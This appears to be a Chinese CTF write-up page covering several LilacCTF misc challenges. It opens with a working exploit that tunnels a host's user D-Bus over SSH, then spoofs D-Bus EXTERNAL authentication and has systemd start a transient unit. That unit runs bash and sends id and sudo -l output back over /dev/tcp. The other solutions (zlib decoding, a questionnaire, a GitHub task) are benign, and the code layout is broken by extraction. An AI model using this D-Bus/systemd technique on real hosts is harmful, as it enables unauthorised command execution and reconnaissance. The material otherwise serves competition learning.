# 1. 转发宿主机 user bus

sshpass -p PASS ssh -p PORT -fN 
\

 -o 
ExitOnForwardFailure
=
yes 
\

 -o 
ServerAliveInterval
=
30
 -o 
ServerAliveCountMax
=
3
 
\

 -o 
StrictHostKeyChecking
=
no -o 
UserKnownHostsFile
=
/dev/null 
\

 -L 40094:/run/user/UID/bus 
\

 USER@HOST

# 2. 建立反向转发并在本地监听回显

nc -l 
45678

sshpass -p PASS ssh -p PORT -fN 
\

 -o 
ExitOnForwardFailure
=
yes 
\

 -o 
ServerAliveInterval
=
30
 -o 
ServerAliveCountMax
=
3
 
\

 -o 
StrictHostKeyChecking
=
no -o 
UserKnownHostsFile
=
/dev/null 
\

 -R 45678:localhost:45678 
\

 USER@HOST

# 3. 通过 D-Bus 触发宿主机执行并回显

python3 - 
<<'PY'

import asyncio

from dbus_next.aio import MessageBus

from dbus_next.auth import AuthExternal

from dbus_next.signature import Variant

UID = 1000

BUS_PORT = 40094

CB_PORT = 45678

class AuthExternalUid(AuthExternal):

 def __init__(self, uid: int):

 super().__init__()

 self._uid = uid

 def _authentication_start(self, negotiate_unix_fd=False) -> str:

 self.negotiate_unix_fd = negotiate_unix_fd

 return f"AUTH EXTERNAL {str(self._uid).encode().hex()}"

async def main():

 bus = await MessageBus(

 bus_address=f"tcp:host=localhost,port={BUS_PORT}",

 auth=AuthExternalUid(UID),

 ).connect()

 intro = await bus.introspect("org.freedesktop.systemd1", "/org/freedesktop/systemd1")

 obj = bus.get_proxy_object("org.freedesktop.systemd1", "/org/freedesktop/systemd1", intro)

 mgr = obj.get_interface("org.freedesktop.systemd1.Manager")

 cmd = rf"""

exec 3<>/dev/tcp/localhost/{CB_PORT}

echo "==id==" >&3

id >&3 2>&3

echo "==sudo -l==" >&3

sudo -n -l >&3 2>&3 || true

"""

 execstart = [["/bin/bash", ["/bin/bash", "-lc", cmd], False]]

 props = [

 ["Description", Variant("s", "ctf oneshot")],

 ["ExecStart", Variant("a(sasb)", execstart)],

 ["Type", Variant("s", "oneshot")],

 ]

 await mgr.call_start_transient_unit("ctf-oneshot.service", "replace", props, [])

asyncio.run(main())

PY
```

来源： misc/ssh/very_good_ssh.md

### Welcome

题目概览：给一段十六进制字符串，前缀 78 9c 明显是 zlib。

#### 特征识别

78 9c 是常见 zlib 头，通常对应 deflate 压缩流
因此直接把整段十六进制当作 zlib 数据处理即可

#### 解法步骤

把十六进制字符串转为原始 bytes
对 bytes 做 zlib 解压
得到明文后按题面格式提交 LilacCTF{...}

#### 常见坑点

处理时不要把中间换行或空格当作数据内容
若解压结果含不可见字符，优先按 bytes 处理再做编码判断

exp 核心片段

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| import binascii import zlib hex_s = "789c..." # 题面十六进制 raw = binascii . unhexlify ( hex_s ) pt = zlib . decompress ( raw ) print ( pt . decode ( errors = "replace" )) |

```
import
 
binascii

import
 
zlib

hex_s
 
=
 
"789c..."
 
# 题面十六进制

raw
 
=
 
binascii
.
unhexlify
(
hex_s
)

pt
 
=
 
zlib
.
decompress
(
raw
)

print
(
pt
.
decode
(
errors
=
"replace"
))
```

来源： 部分writeup/lilacctfmisc/XCTF.md

### Questionnaire

题目概览：问卷/签到类，交互即出 flag。

#### 提交版解法

按页面提示完成问卷或签到交互
提交后页面会显示可提交内容，按题面格式提交 LilacCTF{...}

#### 隐私与合规建议

不要填写真实姓名手机号邮箱等个人信息
若题面要求填写字段，使用与解题无关的占位文本即可

#### 排障要点

若提交后无回显，检查是否漏填必填项
若页面有多步，确保最后一步点击确认提交而不是只保存草稿

exp 核心片段

| 1 2 3 |

```
1

2

3
```

| 按题面进入问卷页面 完成必填项并提交 回显页面给出可提交字符串 |

```
按题面进入问卷页面

完成必填项并提交

回显页面给出可提交字符串
```

来源： 部分writeup/lilacctfmisc/XCTF.md

### Your GitHub, mine

题目概览：GitHub Classroom 与自动验收类交互题。核心是按要求创建仓库并完成指定配置，使后台验收通过并返回可提交内容。

#### 提交版流程

按题面给的 GitHub Classroom 邀请入口接受任务，生成个人仓库
在仓库设置中把仓库改为公开，满足题面要求的可见性条件
连接题目给的交互入口，按菜单创建或登记仓库信息
在仓库的 Issue 区域编辑指定条目，把描述内容改为 @lilacctf-tech 形态的验收标记
回到交互入口触发 check，等待平台验收通过并返回可提交内容

#### 验收点对照

仓库可见性需要是 public。
常见失败是设置未保存或生效延迟。

Issue 标记需要在指定位置包含提及文本。
常见失败是改了错误位置。
或修改后没有提交变更。

平台侧验收需要 check 通过。
常见失败是缓存延迟。
或仓库仍然处于私有状态。

#### 排障要点

确认仓库可见性变更已生效，避免因为缓存或权限导致验收失败
若需要在交互式入口中创建仓库或提交信息，按题面菜单顺序完成即可
GitHub 侧变更到平台侧可见可能有延迟，失败时先等待再重试
若担心账号信息暴露，可以使用临时账号完成任务，不影响解题本质

exp 核心片段

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| from pwn import remote io = remote ( "HOST" , 9999 ) io . sendlineafter ( b "select a function" , b "2" ) io . sendlineafter ( b "repository name" , b "REPO_NAME" ) io . sendlineafter ( b "Issue number" , b "1" ) print ( io . recvline () . decode ( errors = "replace" )) |

```
from
 
pwn
 
import
 
remote

io
 
=
 
remote
(
"HOST"
,
 
9999
)

io
.
sendlineafter
(
b
"select a function"
,
 
b
"2"
)

io
.
sendlineafter
(
b
"repository name"
,
 
b
"REPO_NAME"
)

io
.
sendlineafter
(
b
"Issue number"
,
 
b
"1"
)

print
(
io
.
recvline
()
.
decode
(
errors
=
"replace"
))
```

来源：主： 部分writeup/LilacCTF2026 writeup by Arr3stY0u.md ；补： 部分writeup/lilacctfmisc/XCTF.md

### Similar articles:

XCTF Lilac - launchpad

年度总结 - 2025

PWHhub2022冬季赛密码学习

rCTF2022密码学习

2022四川省赛Crypto_WP
